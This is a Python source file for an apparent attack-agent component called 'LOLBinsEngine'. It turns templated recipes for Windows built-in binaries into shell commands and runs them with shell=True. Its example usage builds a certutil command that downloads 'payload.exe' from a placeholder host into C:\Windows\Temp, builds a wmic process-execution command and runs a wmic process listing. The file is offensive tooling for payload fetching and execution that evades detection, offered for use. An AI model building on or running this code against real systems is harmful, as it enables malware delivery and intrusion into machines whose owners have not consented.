import json
import os
import subprocess

class LOLBinsEngine:
    """
    A class to generate and execute commands using Living Off the Land Binaries (LOLBins).
    """

    def __init__(self, recipes_path='lolbins_recipes.json'):
        """
        Initializes the LOLBinsEngine by loading the recipes from a JSON file.

        :param recipes_path: Path to the JSON file containing the LOLBins recipes.
        """
        if not os.path.exists(recipes_path):
            raise FileNotFoundError(f"Recipes file not found at: {recipes_path}")
        with open(recipes_path, 'r', encoding='utf-8') as f:
            self.recipes = json.load(f)

    def get_available_lolbins(self):
        """
        Returns a list of available LOLBin names from the loaded recipes.
        """
        return list(self.recipes.keys())

    def generate_command(self, lolbin_name, params):
        """
        Generates a command string for a given LOLBin and parameters.

        :param lolbin_name: The name of the LOLBin recipe to use.
        :param params: A dictionary of parameters to format the command with.
        :return: A formatted command string.
        """
        if lolbin_name not in self.recipes:
            raise ValueError(f"LOLBin '{lolbin_name}' not found in recipes.")

        recipe = self.recipes[lolbin_name]
        required_params = recipe.get('params', [])

        # Ensure all required parameters are provided
        for param in required_params:
            if param not in params:
                raise ValueError(f"Missing required parameter '{param}' for LOLBin '{lolbin_name}'.")

        # Format the command string with the provided parameters
        try:
            return recipe['command'].format(**params)
        except KeyError as e:
            raise ValueError(f"Invalid parameter '{e}' provided for LOLBin '{lolbin_name}'.")

    def execute_command(self, command, timeout=30):
        """
        Executes a given command on the system and returns the output.

        NOTE: This is intended for local execution on the agent side.

        :param command: The full command string to execute.
        :param timeout: The timeout for the command execution in seconds.
        :return: A dictionary containing the stdout, stderr, and return code.
        """
        try:
            result = subprocess.run(
                command,
                shell=True,
                capture_output=True,
                text=True,
                timeout=timeout,
                check=False  # Do not raise exception on non-zero exit codes
            )
            return {
                "stdout": result.stdout,
                "stderr": result.stderr,
                "returncode": result.returncode
            }
        except subprocess.TimeoutExpired:
            return {
                "stdout": "",
                "stderr": f"Command timed out after {timeout} seconds.",
                "returncode": -1
            }
        except Exception as e:
            return {
                "stdout": "",
                "stderr": f"An unexpected error occurred: {str(e)}",
                "returncode": -1
            }

if __name__ == '__main__':
    # Example usage of the LOLBinsEngine
    try:
        engine = LOLBinsEngine()

        # List available LOLBins
        print("Available LOLBins:")
        for name in engine.get_available_lolbins():
            print(f"  - {name}")
        print("-" * 20)

        # 1. Generate a command to download a file with certutil
        print("Generating 'certutil_download' command...")
        certutil_params = {
            'url': 'http://example.com/payload.exe',
            'local_path': 'C:\\Windows\\Temp\\payload.exe'
        }
        certutil_command = engine.generate_command('certutil_download', certutil_params)
        print(f"  Generated command: {certutil_command}\n")

        # 2. Generate a command to execute a process with wmic
        print("Generating 'wmic_exec' command...")
        wmic_params = {'command': 'calc.exe'}
        wmic_command = engine.generate_command('wmic_exec', wmic_params)
        print(f"  Generated command: {wmic_command}\n")

        # 3. Example of executing a simple command (use with caution)
        # On non-Windows, this will fail, which is expected.
        print("Executing 'wmic.exe process list' (this will fail on non-Windows)...")
        output = engine.execute_command("wmic.exe process list")
        print(f"  STDOUT: {output['stdout']}")
        print(f"  STDERR: {output['stderr']}")
        print(f"  Return Code: {output['returncode']}")

    except (FileNotFoundError, ValueError) as e:
        print(f"Error: {e}")
